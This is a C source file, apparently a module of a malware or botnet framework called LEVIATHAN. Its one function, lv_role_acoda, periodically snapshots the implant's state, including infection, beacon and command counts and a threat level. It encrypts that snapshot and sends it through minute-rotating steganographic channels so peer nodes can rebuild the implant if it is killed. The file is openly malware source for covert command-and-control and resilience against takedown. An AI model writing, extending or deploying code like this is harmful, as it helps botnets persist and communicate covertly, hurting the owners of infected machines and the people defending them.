/*
 * LEVIATHAN — ACODA (Async Cyclic Op-cache vault Driver & Archivist,
 * Tier 4)
 * End-of-cycle archival. At most once every 2 hours, snapshots the
 * running state into a K-of-N shard set (lv_crypto_encrypt), ships it
 * via the stego channels rotating by minute, so peers can rebuild us
 * if we're killed.
 *
 * The opposite of an upgrade — it's a "freeze and disperse".
 */

#include "../include/roles.h"

static u64 g_acoda_last_archive;

void lv_role_acoda(void) {
    u64 now = GetTickCount64();
    if (now - g_acoda_last_archive < 2 * 60 * 60 * 1000) return;
    g_acoda_last_archive = now;

    u8 snap[256];
    u32 sl = 0;
    *(u32 *)(snap + sl) = g_state.node_id;          sl += 4;
    *(u32 *)(snap + sl) = g_state.mod_count;        sl += 4;
    *(u32 *)(snap + sl) = g_state.peer_count;       sl += 4;
    *(u32 *)(snap + sl) = g_state.infection_count;  sl += 4;
    *(u32 *)(snap + sl) = g_state.beacon_count;     sl += 4;
    *(u32 *)(snap + sl) = g_state.cmd_count;        sl += 4;
    *(u64 *)(snap + sl) = g_state.boot_time;        sl += 8;
    *(u64 *)(snap + sl) = now;                       sl += 8;
    *(float *)(snap + sl) = g_state.threat_level;   sl += 4;
    snap[sl++] = (u8)g_state.mode;

    u8 cipher[1024];
    u32 clen = 0;
    lv_crypto_encrypt(snap, sl, cipher, &clen);

    int chan = (int)((now / 60000) % 6);
    lv_stego_send(cipher, clen, chan);
}
